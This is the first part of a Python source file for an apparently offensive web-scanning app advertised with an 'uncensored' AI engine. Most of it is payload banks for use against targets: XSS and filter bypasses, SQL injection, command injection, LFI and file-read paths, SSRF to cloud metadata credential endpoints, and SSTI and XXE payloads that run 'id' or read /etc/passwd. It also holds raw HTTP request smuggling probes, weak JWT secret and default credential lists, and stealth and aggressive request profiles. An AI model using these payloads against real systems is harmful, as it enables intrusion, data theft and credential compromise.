#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================
 IBRAR CYBER SECURITY AI  v11.0.0 (2026)  ANDROID APK EDITION
 Engine: Venice AI — V4.1 Flash Uncensored
 100% internet-only: koi termux / x11 / proot / binary nahi
 Kivy UI · pure-python recon + diff engine + exploit chains
================================================================
 PART 1/6 : base, platform, config, palette, utils, i18n, NLU,
            payload banks, mutation engine, CVE/secret DBs, gate
================================================================
"""
import os, re, ssl, sys, json, time, queue, base64, socket, secrets, shutil
import hashlib, random, html, uuid, threading, argparse, itertools, hmac
import subprocess, http.cookiejar, tempfile, zipfile, tarfile, platform
import signal, struct, binascii, string
import urllib.request, urllib.parse, urllib.error
from math import log2
import ipaddress
from pathlib import Path
from datetime import datetime, timezone
from collections import deque, defaultdict, OrderedDict
from concurrent.futures import ThreadPoolExecutor

APP_NAME  = "IBRAR CYBER SECURITY AI"
ENGINE    = "Venice AI Engine · V4.1 Flash Uncensored"
VERSION   = "11.0.0 (2026) APK"
WATERMARK = "⚡ Ibrar Cyber AI  ×  Venice AI Engine"
COPYRIGHT = "© Ibrar Cyber Security AI · Engine Venice AI"

# ============================================================ platform
IS_ANDROID = bool(os.environ.get("ANDROID_ARGUMENT")
                  or os.environ.get("ANDROID_PRIVATE")
                  or os.environ.get("P4A_BOOTSTRAP"))
IS_DESKTOP = not IS_ANDROID
SHELL = "/system/bin/sh" if IS_ANDROID else "/bin/sh"
ANDROID_BINS = ("sh", "ping", "getprop", "am", "dumpsys", "settings", "date", "ls", "cat")


def _resolve_app_dir() -> Path:
    forced = os.environ.get("IBRAR_APP_DIR")
    if forced:
        return Path(forced)
    if os.environ.get("ANDROID_PRIVATE"):
        return Path(os.environ["ANDROID_PRIVATE"]) / "ibrar_cyber_ai"
    if os.environ.get("ANDROID_APP_PATH"):
        return Path(os.environ["ANDROID_APP_PATH"]) / "files" / "ibrar_cyber_ai"
    return Path.home() / ".ibrar_cyber_ai"


def _safe_dir(p: Path) -> Path:
    try:
        p.mkdir(parents=True, exist_ok=True)
        probe = p / ".write_probe"
        probe.write_text("x", encoding="utf-8")
        probe.unlink()
        return p
    except Exception:
        alt = Path(tempfile.gettempdir()) / "ibrar_cyber_ai"
        alt.mkdir(parents=True, exist_ok=True)
        return alt


APP_DIR     = _safe_dir(_resolve_app_dir())
REPORTS_DIR = _safe_dir(APP_DIR / "reports")
EVID_DIR    = _safe_dir(APP_DIR / "evidence")
MEM_DIR     = _safe_dir(APP_DIR / "memory")
PLUGIN_DIR  = _safe_dir(APP_DIR / "plugins")
BIN_DIR     = _safe_dir(APP_DIR / "bin")
CACHE_DIR   = _safe_dir(APP_DIR / "cache")
WL_DIR      = _safe_dir(APP_DIR / "wordlists")
USERS_FILE  = APP_DIR / "users.json"
SETTINGS    = APP_DIR / "settings.json"
LOG_FILE    = APP_DIR / "ibrar.log"
CORE_LOG    = APP_DIR / "hacker_core.log"
STATE_FILE  = APP_DIR / "provision_state.json"

os.environ["PATH"] = f"{BIN_DIR}:{os.environ.get('PATH', '')}"

UA_POOL = [
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0 Safari/537.36",
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0 Safari/537.36 Edg/132.0",
 "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0 Safari/537.36",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
 "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0 Mobile Safari/537.36",
 "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1",
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
 "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0",
]
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) IbrarCyberAI/11.0"

BG = "#ffffff"; PANEL = "#f7f9fc"; CARD = "#eef3f8"; CARD_HI = "#e2ebf5"
BORDER = "#cbd5e1"; ACCENT = "#0284c7"; CYAN = "#0369a1"; VIOLET = "#6d28d9"
TEXT = "#0f172a"; MUTED = "#475569"; GREEN = "#15803d"; RED = "#dc2626"
ORANGE = "#c2410c"; GOLD = "#b45309"; CONSOLE_BG = "#02060c"; CONSOLE_FG = "#8ec9ff"
PINK = "#be185d"; TEAL = "#0f766e"

FONT = "Roboto"; MONO = "RobotoMono"; URDU_FONT = "NotoNastaliqUrdu"

DEFAULT_USER = "admin"; DEFAULT_PASS = "ibrar2026"
MAX_BODY = 3_000_000; MAX_REDIRECTS = 8; MAX_OUT = 600_000; LINE_KEEP = 6000
ANSI = re.compile(r"\x1b\[[0-9;?]*[a-zA-Z]")

DEPTHS = {"Quick": (10, 60, 6), "Deep": (22, 180, 10),
          "Full": (40, 300, 16), "Paranoid": (70, 450, 24)}
BUDGET = {"Quick": 30, "Deep": 70, "Full": 130, "Paranoid": 220}

PROFILES = {
 "Stealth":    {"rps": 2,  "conc": 3,  "ua": False, "delay": (0.8, 2.2), "jitter": 0.45},
 "Normal":     {"rps": 10, "conc": 8,  "ua": True,  "delay": (0.0, 0.3), "jitter": 0.2},
 "Aggressive": {"rps": 40, "conc": 20, "ua": True,  "delay": (0.0, 0.0), "jitter": 0.05},
 "BugBounty":  {"rps": 15, "conc": 10, "ua": True,  "delay": (0.1, 0.5), "jitter": 0.25},
}

SEV_W = {"critical": 46, "high": 26, "medium": 12, "low": 4, "info": 1}
SEV_ORDER = ["critical", "high", "medium", "low", "info"]
SEV_COL = {"critical": "#ff2d55", "high": RED, "medium": ORANGE, "low": GOLD, "info": ACCENT}

RISKY_PORTS = {21: "FTP", 22: "SSH", 23: "Telnet", 111: "rpcbind", 135: "MSRPC",
               139: "NetBIOS", 445: "SMB", 512: "rexec", 513: "rlogin", 873: "rsync",
               1433: "MSSQL", 1521: "Oracle", 2049: "NFS", 2181: "ZooKeeper",
               2375: "Docker", 2376: "Docker-TLS", 3260: "iSCSI", 3306: "MySQL",
               3389: "RDP", 5432: "PostgreSQL", 5601: "Kibana", 5672: "RabbitMQ",
               5900: "VNC", 5984: "CouchDB", 6379: "Redis", 7001: "WebLogic",
               8080: "Tomcat", 8081: "Nexus", 8161: "ActiveMQ", 8500: "Consul",
               8529: "ArangoDB", 8888: "Jupyter", 8983: "Solr", 9000: "Portainer",
               9042: "Cassandra", 9090: "Prometheus", 9200: "Elasticsearch",
               9300: "ES-Transport", 11211: "Memcached", 15672: "RabbitMQ-Mgmt",
               27017: "MongoDB", 27018: "MongoDB", 50000: "SAP", 50070: "HDFS",
               61616: "ActiveMQ-OpenWire", 10250: "Kubelet", 6443: "K8s-API"}

TOP_PORTS = [21, 22, 23, 25, 53, 80, 81, 110, 111, 135, 139, 143, 161, 389, 443, 445,
             465, 512, 513, 514, 587, 631, 636, 873, 993, 995, 1025, 1080, 1433, 1521,
             1723, 2049, 2082, 2083, 2181, 2375, 2376, 3000, 3128, 3260, 3306, 3389,
             3690, 4000, 4443, 4444, 4505, 4506, 5000, 5432, 5555, 5601, 5672, 5900,
             5901, 5984, 6000, 6379, 6443, 7001, 7002, 7077, 8000, 8008, 8009, 8010,
             8032, 8042, 8069, 8080, 8081, 8088, 8090, 8161, 8181, 8200, 8300, 8443,
             8500, 8529, 8834, 8880, 8888, 8983, 9000, 9001, 9042, 9090, 9091, 9200,
             9300, 9418, 9443, 9999, 10000, 10250, 11211, 15672, 16379, 27017, 27018,
             28017, 50000, 50070, 61616]
SERVICE = {p: v.lower() for p, v in RISKY_PORTS.items()}
SERVICE.update({80: "http", 443: "https", 8080: "http-alt", 8443: "https-alt",
                53: "dns", 25: "smtp", 110: "pop3", 143: "imap", 389: "ldap",
                161: "snmp", 111: "rpcbind"})

INTERESTING_HDRS = ["server", "x-powered-by", "x-aspnet-version", "x-generator",
                    "x-drupal-cache", "x-runtime", "via", "x-cache", "cf-ray",
                    "x-amz-cf-id", "x-azure-ref", "x-vercel-id", "x-served-by",
                    "x-turbo-charged-by", "x-shopify-stage", "x-github-request-id",
                    "x-backend-server", "x-envoy-upstream-service-time", "x-litespeed-cache"]

COMMON_PATHS = ["robots.txt", "sitemap.xml", ".git/HEAD", ".git/config", ".env",
                ".env.bak", ".env.local", ".env.production", "admin/", "login",
                "phpinfo.php", "server-status", "backup.zip", "backup.sql",
                "wp-admin/", "api/", "graphql", "swagger-ui/", "swagger.json",
                "openapi.json", "v2/api-docs", ".well-known/security.txt",
                "crossdomain.xml", "config.php.bak", "web.config", "Dockerfile",
                "docker-compose.yml", ".DS_Store", "composer.json", "package.json",
                ".htaccess", "actuator", "actuator/health", "actuator/env", "debug",
                "console", "trace", ".svn/entries", "elmah.axd", "server-info",
                "phpmyadmin/", ".well-known/change-password", "health", "metrics"]

BUILTIN_PATHS = """admin admin/ login signin api api/v1 api/v2 api/v3 .git/HEAD .git/config
.git/logs/HEAD .env .env.bak .env.local .env.production .env.dev .svn/entries .svn/wc.db
.hg/hgrc .DS_Store robots.txt sitemap.xml security.txt .well-known/security.txt
.well-known/openid-configuration .well-known/jwks.json backup backup.zip backup.tar.gz
backup.sql db.sql dump.sql data.sql config.php.bak config.json appsettings.json web.config
composer.json composer.lock package.json package-lock.json yarn.lock .htaccess Dockerfile
docker-compose.yml phpinfo.php info.php server-status server-info console debug trace
actuator actuator/env actuator/health actuator/heapdump actuator/mappings actuator/beans
actuator/threaddump actuator/httptrace actuator/loggers swagger.json openapi.json
swagger-ui/ swagger-ui/index.html v2/api-docs v3/api-docs api-docs graphql graphiql
playground upload uploads files tmp temp test dev staging old _old bak .bak index.php.bak
wp-config.php wp-config.php.bak wp-admin/ wp-login.php wp-json/ xmlrpc.php administrator
phpmyadmin/ adminer.php adminer/ metrics health env id_rsa .ssh/authorized_keys
.bash_history crossdomain.xml clientaccesspolicy.xml elmah.axd trace.axd jolokia
jolokia/version api/users api/admin api/config api/debug api/health api/status api/metrics
api/v1/users api/v1/admin readme.md README.md CHANGELOG.md LICENSE .gitignore users.json
admin.json settings.json config.yaml config.yml .editorconfig server.js app.js main.js
vendor/ node_modules/ static/ assets/ css/ js/ img/ images/ docs/ v1/ v2/ rest/ rpc/
sockjs-node/ socket.io/ websocket ws/ cgi-bin/ cgi/ bin/ lib/ include/ inc/ src/
login.php login.html login.aspx login.jsp login.do auth/ authenticate/ signin/ signup/
register/ logout/ password/ reset/ forgot/ account/ profile/ dashboard/ portal/ cpanel/
manager/ manager/html host-manager/ admin/login/ admin/index.php administrator/index.php
adminer.php pma/ mysql/ postgres/ db/ database/ redis/ mongo/ elastic/ kibana/ grafana/
jenkins/ hudson/ gitlab/ github/ jira/ confluence/ sonar/ nexus/ artifactory/ harbor/
kubernetes/ k8s/ docker/ portainer/ rancher/ traefik/ nginx-status/ apache-status/""".split()

API_PATHS = ["api", "api/v1", "api/v2", "api/v3", "api/health", "api/status", "api/version",
             "api/users", "api/user", "api/me", "api/admin", "api/config", "api/debug",
             "api/metrics", "api/token", "api/auth", "api/login", "api/register",
             "api/upload", "api/search", "api/export", "api/backup", "graphql", "graphiql",
             "v1", "v2", "v3", "rest", "rpc", "api/swagger.json", "api/openapi.json",
             "api/docs", "api/v1/swagger.json", ".well-known/openid-configuration"]

DEEP_PATHS = ["actuator", "actuator/env", "actuator/heapdump", "actuator/mappings",
              "actuator/beans", "actuator/threaddump", "actuator/httptrace",
              "actuator/loggers", "actuator/configprops", "actuator/gateway/routes",
              "_debugbar/open", "__debugger__", "_profiler/phpinfo", "console", "debug",
              "trace", "jolokia", "jolokia/version", "jolokia/list", "metrics", "health",
              "env", "config.json", "appsettings.json", "web.config", "phpinfo.php",
              "info.php", "server-status", "server-info", "elmah.axd", "trace.axd",
              "adminer.php", "db.php", "dump.sql", "db.sql", "backup", "site.zip",
              "www.zip", ".git/config", ".git/HEAD", ".gitignore", ".svn/wc.db",
              ".hg/hgrc", ".env.local", ".env.production", ".env.dev", ".env.backup",
              "docker-compose.yml", "Dockerfile", "composer.lock", "yarn.lock",
              "package-lock.json", "id_rsa", ".ssh/authorized_keys", ".htpasswd",
              "web.xml", "application.properties", "application.yml", "bootstrap.yml",
              "secrets.yml", "credentials.json", "service-account.json", "kubeconfig",
              ".aws/credentials", ".npmrc", ".pypirc", ".dockercfg", "Thumbs.db"]

ADMIN_PANELS = ["admin", "admin/", "admin/login", "admin/index", "login", "login/",
                "manager/html", "wp-login.php", "wp-admin/", "administrator", "administrator/",
                "phpmyadmin/", "pma/", "adminer.php", "api/login", "api/auth", "auth",
                "signin", "dashboard", "cpanel", "webadmin", "adminarea", "portal",
                "jenkins/", "grafana/", "kibana/", "sonar/", "nexus/", "harbor/",
                "jupyter/", "portainer/", "rabbitmq/", "solr/", "actuator/"]

# ============================================================ payload banks
XSS_HTML   = ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>',
              '<svg/onload=alert(1)>', '<body onload=alert(1)>',
              '<details open ontoggle=alert(1)>', '<iframe srcdoc="<script>alert(1)</script>">',
              '<video><source onerror=alert(1)>', '<marquee onstart=alert(1)>',
              '<input autofocus onfocus=alert(1)>', '<select autofocus onfocus=alert(1)>',
              '<math><mtext><table><mglyph><svg><mtext><style><img src=x onerror=alert(1)>']
XSS_ATTR_D = ['"><script>alert(1)</script>', '"><img src=x onerror=alert(1)>',
              '"><svg/onload=alert(1)>', '" onmouseover="alert(1)" x="',
              '"><iframe src=javascript:alert(1)>', '" autofocus onfocus="alert(1)" x="']
XSS_ATTR_S = ["'><script>alert(1)</script>", "'><img src=x onerror=alert(1)>",
              "'><svg/onload=alert(1)>", "' onmouseover='alert(1)' x='",
              "'-alert(1)-'", "';alert(1);//"]
XSS_JS     = ["'-alert(1)-'", '";alert(1);//', "\\'-alert(1)-\\'", '${alert(1)}',
              "'+alert(1)+'", '`;alert(1);//']
XSS_URI    = ["javascript:alert(1)", "javascript:alert(document.domain)",
              "data:text/html,<script>alert(1)</script>", "//evil.example/xss"]
XSS_POLY   = ['jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */onerror=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(1)//>\\x3e',
              '\'"><svg/onload=alert(1)>', '"><img src=x onerror=alert(1)>',
              '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
              '<script>alert(1)</script>', '"><script>alert(1)</script>']
XSS_P = XSS_HTML[:4] + XSS_ATTR_D[:2] + XSS_ATTR_S[:2]
XSS_BYPASS = ['<ScRiPt>alert(1)</ScRiPt>', '<scr<script>ipt>alert(1)</script>',
              '<svg/onload=alert`1`>', '"><svg onload=confirm(1)>',
              "'\"><img src=x onerror=alert(1) //>", '<img src=x onerror=alert(1)/>',
              '<<script>alert(1);//<</script>', '<script>alert(1)<!--',
              '<img/src=x/onerror=alert(1)>', '<svg onload=alert(1)//>']
XSS_MARK = ("<script>alert(1)</script>", "<img src=x onerror=alert(1)>")
XSS_SINKS = ("innerhtml", "outerhtml", "document.write", "eval(", "settimeout(",
             "setinterval(", "insertadjacenthtml", "dangerouslysetinnerhtml",
             "location.hash", "location.search", "document.referrer", "postmessage",
             "$.html(", ".append(", "v-html")

SQL_ERR_P = ["'", '"', "'-- -", "')-- -", "';", "'||'", "\\", "' AND 1=1-- -",
             "') AND 1=1-- -", "' AND '1'='1", "1'", "'/*", "'#", "`", "')/*",
             "' AND 1=2-- -", "1 AND 1=1", "1 AND 1=2", "' OR 'a'='a", "' OR 'a'='b"]
SQL_BOOL_PAIRS = [("' AND 1=1-- -", "' AND 1=2-- -"),
                  ("' AND '1'='1", "' AND '1'='2"),
                  ("1 AND 1=1", "1 AND 1=2"),
                  ("') AND 1=1-- -", "') AND 1=2-- -"),
                  ("' AND SLEEP(0)=0-- -", "' AND SLEEP(0)=1-- -"),
                  ("' AND 1 LIKE 1-- -", "' AND 1 LIKE 2-- -")]
SQL_TIME_P = ["' AND SLEEP(6)-- -", "' AND SLEEP(6)#", "1) AND SLEEP(6)-- -",
              "'||pg_sleep(6)-- -", "';WAITFOR DELAY '0:0:6'-- -",
              "' AND (SELECT 1 FROM (SELECT SLEEP(6))a)-- -",
              "' AND 1=(SELECT 1 FROM PG_SLEEP(6))-- -", "1 AND SLEEP(6)",
              "' AND SLEEP(6) AND '1'='1", "') AND SLEEP(6) AND ('1'='1"]
SQL_UNION = ["' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -",
             "' UNION SELECT NULL,NULL,NULL-- -", "' UNION SELECT NULL,NULL,NULL,NULL-- -",
             "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -", "' UNION ALL SELECT NULL-- -"]
SQL_ORDER = ["' ORDER BY 1-- -", "' ORDER BY 5-- -", "' ORDER BY 10-- -",
             "' ORDER BY 20-- -", "' ORDER BY 50-- -"]
SQL_ERR_SIG = ["sql syntax", "mysql_fetch", "ora-0", "ora-1", "sqlite", "postgresql",
               "unclosed quotation", "odbc", "microsoft ole db", "quoted string",
               "syntax error at or near", "pg_query", "warning: mysql",
               "you have an error in your sql", "jdbc", "npgsql", "sqlstate",
               "microsoft sql server", "invalid query", "division by zero",
               "unknown column", "supplied argument is not a valid"]
SQL_ERR = tuple(SQL_ERR_SIG)
SQL_ERR_TOK = SQL_ERR_SIG
DBMS_SIG = {"MySQL": ["mysql", "mariadb", "you have an error in your sql"],
            "PostgreSQL": ["postgresql", "pg_query", "syntax error at or near"],
            "MSSQL": ["microsoft sql server", "odbc sql server", "unclosed quotation mark"],
            "Oracle": ["ora-0", "oracle", "quoted string not properly terminated"],
            "SQLite": ["sqlite", "sqlite3", "unrecognized token"],
            "MongoDB": ["mongo", "bson", "cast to objectid"]}
SQL_META = ["' UNION SELECT @@version-- -", "' UNION SELECT version()-- -",
            "' UNION SELECT banner FROM v$version-- -",
            "' AND 1=CONVERT(int,@@version)-- -", "' UNION SELECT sqlite_version()-- -"]

CMDI_P = [";id", "|id", "||id", "&id", "&&id", "$(id)", "`id`", "%0aid", ";id;",
          "' ; id ; '", '";id;"', "; id", "| id", ";whoami", "|whoami",
          "$(whoami)", "`whoami`", "; uname -a", "| uname -a", "%0a id"]
CMDI_SIG = ["uid=", "gid=", "groups=", "root:x:0:0", "www-data", "nt authority",
            "linux ", "gnu/linux", "darwin kernel", "volume serial number"]
CMDI_TIME = [";sleep 6", "|sleep 6", "&&sleep 6", "$(sleep 6)", "`sleep 6`",
             ";ping -c 6 127.0.0.1", "& ping -n 6 127.0.0.1"]

LFI_P = ["../../../../etc/passwd", "../../../etc/passwd", "../../etc/passwd",
         "....//....//....//etc/passwd", "..%2f..%2f..%2fetc/passwd",
         "..%252f..%252f..%252fetc/passwd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
         "/etc/passwd", "/etc/passwd%00", "....\\....\\....\\windows\\win.ini",
         "..\\..\\..\\windows\\win.ini", "/etc/hostname", "/proc/self/environ",
         "/proc/self/cmdline", "/proc/version", "/etc/hosts", "/etc/issue",
         "php://filter/convert.base64-encode/resource=index.php",
         "php://filter/convert.base64-encode/resource=../config.php",
         "php://filter/read=string.rot13/resource=index.php",
         "file:///etc/passwd", "file:///c:/windows/win.ini",
         "data://text/plain;base64,cm9vdDp4OjA6MDp9", "expect://id"]
LFI_SIG = ["root:x:0:0", "daemon:x:", "DOCUMENT_ROOT", "PD9waHA", "[boot loader]",
           "[fonts]", "PATH=", "Linux version", "localhost"]

SSRF_P = ["http://127.0.0.1:80", "http://localhost:80", "http://[::1]:80",
          "http://127.0.0.1:22", "http://127.0.0.1:6379", "http://127.0.0.1:9200",
          "http://169.254.169.254/latest/meta-data/",
          "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
          "http://169.254.169.254/latest/user-data",
          "http://metadata.google.internal/computeMetadata/v1/",
          "http://metadata.google.internal/computeMetadata/v1/project/project-id",
          "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
          "http://100.100.100.200/latest/meta-data/",
          "http://169.254.169.254/metadata/v1.json",
          "http://127.0.0.1:8080/actuator/env", "http://127.0.0.1:8500/v1/kv/",
          "http://2130706433/", "http://0x7f000001/", "http://0177.0.0.1/",
          "http://127.1/", "http://[0:0:0:0:0:ffff:127.0.0.1]/",
          "http://127.0.0.1:11211/stats", "http://127.0.0.1:2375/version",
          "dict://127.0.0.1:11211/stats", "gopher://127.0.0.1:6379/_INFO",
          "file:///etc/passwd", "http://localhost:5432"]
SSRF_SIG = ["ami-", "instance-id", "iam/", "security-credentials", "computemetadata",
            "ssh-2.0", "redis_version", "127.0.0.1", "project-id", "availabilityzone",
            "metadata", "version", "hostname", "root:x:0:0", "server:"]

SSTI_MATRIX = [("{{7*7}}", "49", "Jinja2/Twig/Nunjucks"),
               ("${7*7}", "49", "Freemarker/JSP-EL"),
               ("#{7*7}", "49", "Ruby/RubyOnRails"),
               ("<%=7*7%>", "49", "ERB/EJS"),
               ("{7*7}", "49", "Smarty/Generic"),
               ("{{7*'7'}}", "7777777", "Jinja2"),
               ("{{7*'7'}}", "49", "Twig"),
               ("${{7*7}}", "49", "Velocity/Thymeleaf"),
               ("@(7*7)", "49", "Razor"),
               ("*{7*7}", "49", "Spring-SpEL"),
               ("[[7*7]]", "49", "Thymeleaf-inline"),
               ("{{= 7*7}}", "49", "Handlebars"),
               ("#(7*7)", "49", "Play")]
SSTI_DEEP = ["{{config}}", "{{self.__class__}}", "{{''.__class__.__mro__}}",
             "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*7}}@", "{{7*7}}|",
             "{{cycler.__init__.__globals__.os.popen('id').read()}}",
             "${7*7}${7*7}", "{{request}}", "{{''['__class__']}}",
             "${T(java.lang.Runtime).getRuntime().exec('id')}",
             "%{7*7}", "@{7*7}"]

XXE_P = ['<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
         '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]><r>&x;</r>',
         '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://COLLAB/x.dtd">%p;]><r>&x;</r>',
         '<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><r>&x;</r>',
         '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>']
XXE_SIG = ["root:x:0:0", "[boot loader]", "PD9waHA", "daemon:x:"]

NOSQL_P = ["[$ne]=x", "[$gt]=", "[$regex]=.*", "' || '1'=='1", "' || 1==1//",
           '{"$ne":null}', '{"$gt":""}', '{"$regex":".*"}', '{"$where":"1==1"}',
           '{"username":{"$ne":null},"password":{"$ne":null}}',
           "admin'||'1'=='1", "[$exists]=true"]
NOSQL_SIG = ["token", "dashboard", "logout", "welcome", "sign out", "authenticated"]

LDAP_P = ["*", "*)(uid=*", "admin*", "*))(|(uid=*", ")(|(cn=*", "*)(|(password=*))",
          "admin)(&(1=1", "\\2a", "*)(objectClass=*"]
LDAP_SIG = ["dn:", "objectclass", "dc=", "cn=", "directory", "ldap"]

CRLF_P = ["%0d%0aX-Injected: ibrar", "%0aX-Injected: ibrar", "%0d%0aSet-Cookie:ibrar=1",
          "%E5%98%8A%E5%98%8DX-Injected: ibrar", "ibrar%0d%0aX-Injected: ibrar",
          "%23%0d%0aX-Injected: ibrar"]

REDIR_P = ["//evil.example", "https://evil.example", "///evil.example",
           "https:evil.example", "\\evil.example", "//evil.example/%2f..",
           "https://evil.example@target.example", "/\\evil.example",
           "////evil.example", "http://evil.example", "//evil.example:80",
           "%2f%2fevil.example", "https:%2f%2fevil.example"]
REDIR_NAMES = ["redirect", "url", "next", "return", "returnurl", "return_url", "dest",
               "destination", "r", "to", "goto", "continue", "callback", "cb",
               "redirect_uri", "redirect_url", "target", "link", "out", "view",
               "image", "file", "path", "page", "site", "ref", "referer", "checkout"]

MASSASSIGN = [("role", "admin"), ("roles", "admin"), ("is_admin", "true"),
              ("admin", "1"), ("isAdmin", "true"), ("verified", "true"),
              ("email_verified", "true"), ("plan", "pro"), ("tier", "enterprise"),
              ("balance", "999999"), ("credits", "999999"), ("active", "true"),
              ("id", "1"), ("user_id", "1"), ("owner", "1"), ("permissions", "all")]

PROTO_P = ["__proto__[polluted]=ibrar", "__proto__.polluted=ibrar",
           "constructor[prototype][polluted]=ibrar",
           "constructor.prototype.polluted=ibrar", "__proto__[isAdmin]=true",
           "constructor[prototype][isAdmin]=true"]
PROTO_JSON = ['{"__proto__":{"polluted":"ibrar"}}',
              '{"constructor":{"prototype":{"polluted":"ibrar"}}}']

HOSTHDR = [("Host", "evil.example"), ("X-Forwarded-Host", "evil.example"),
           ("X-Forwarded-Server", "evil.example"), ("X-Host", "evil.example"),
           ("X-Original-URL", "/admin"), ("X-Rewrite-URL", "/admin"),
           ("X-Forwarded-For", "127.0.0.1"), ("X-Client-IP", "127.0.0.1"),
           ("X-Remote-Addr", "127.0.0.1"), ("X-Real-IP", "127.0.0.1"),
           ("X-Custom-IP-Authorization", "127.0.0.1"),
           ("X-Originating-IP", "127.0.0.1"), ("Forwarded", "for=127.0.0.1;host=evil.example"),
           ("X-Forwarded-Proto", "http"), ("X-Forwarded-Scheme", "http"),
           ("X-HTTP-Method-Override", "PUT"), ("X-Method-Override", "PUT")]

SMUGGLE_PROBES = {
 "CL.TE": ("POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 35\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /ibrar404 HTTP/1.1\r\nX: y\r\n\r\n"),
 "TE.CL": ("POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n5e\r\nPOST /ibrar404 HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n"),
 "TE.TE": ("POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nTransfer-encoding: cow\r\nConnection: keep-alive\r\n\r\n5e\r\nPOST /ibrar404 HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n"),
 "CL.0":  ("POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\nGET /ibrar404 HTTP/1.1\r\nHost: {host}\r\n\r\n"),
}

BYPASS_SUFFIX = ["/", "//", "/.", "/..;/", "%20", "%09", "?", "#", ";/", "/%2e",
                 ".json", ".html", ".css", "/..", "/./", "%2f", "/*", "/~",
                 "/?x=1", ";.css", "/.", "/..%00", "/%00", "?dump"]
BYPASS_PREFIX = ["/", "//", "/./", "/../", "/%2e/", "/.;/", "/..;/", "/ADMIN", "/Admin",
                 "/%41dmin", "/admin/", "////"]

JWT_WEAK = ["secret", "password", "123456", "12345678", "changeme", "jwt", "jwtsecret",
            "mysecret", "supersecret", "admin", "key", "private", "token", "s3cr3t",
            "your-256-bit-secret", "secretkey", "test", "dev", "development",
            "production", "staging", "qwerty", "letmein", "welcome", "abc123",
            "secret123", "password123", "jwt_secret", "jwt-secret", "JWT_SECRET",
            "my_secret_key", "super_secret", "topsecret", "hunter2", "root", "toor",
            "app", "api", "backend", "server", "web", "auth", "jwtkey", "jwt_key",
            "signing_key", "signkey", "hmac", "sha256", "secret_key", "SECRET_KEY",
            "flask", "django", "laravel", "spring", "node", "express", "rails",
            "supersecretkey", "verysecret", "extremelysecret", "nottelling",
            "change_me", "change-me", "changethis", "please_change", "default",
            "defaultsecret", "initial", "initialsecret", "keyboard", "cat",
            "0", "1", "true", "false", "null", "undefined", "aaa", "abc",
            "a", "b", "c", "x", "y", "z", "test123", "testkey", "test_secret",
            "your_jwt_secret", "YOUR_SECRET_KEY", "jwt-token", "tokenkey",
            "ibrar", "ibrar2026", "venice", "veniceai", "cyber", "hacker"]
JWT_HEADERS = ["Authorization", "X-Auth-Token", "X-Access-Token", "X-Api-Key",
               "X-Token", "Token", "Bearer"]

DEFAULT_CREDS = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
                 ("admin", "123456"), ("admin", "changeme"), ("admin", "admin@123"),
                 ("admin", "letmein"), ("admin", "welcome"), ("admin", "password1"),
                 ("root", "root"), ("root", "toor"), ("root", "password"),
                 ("root", "123456"), ("test", "test"), ("test", "test123"),
                 ("guest", "guest"), ("user", "user"), ("administrator", "administrator"),
                 ("administrator", "password"), ("tomcat", "tomcat"), ("manager", "manager"),
                 ("jenkins", "jenkins"), ("grafana", "admin"), ("kibana", "kibana"),
                 ("elastic", "changeme"), ("postgres", "postgres"), ("mysql", "mysql"),
                 ("oracle", "oracle"), ("sa", "sa"), ("admin", "ibrar2026")]

BACKUP_EXT = [".bak", ".old", ".orig", ".save", "~", ".swp", ".txt", ".zip",
              ".tar.gz", ".sql", ".dump", ".1", ".copy", ".backup", ".dist",
              ".inc", ".save.1", ".bak1", ".php.bak", ".old.1", ".zip.1"]

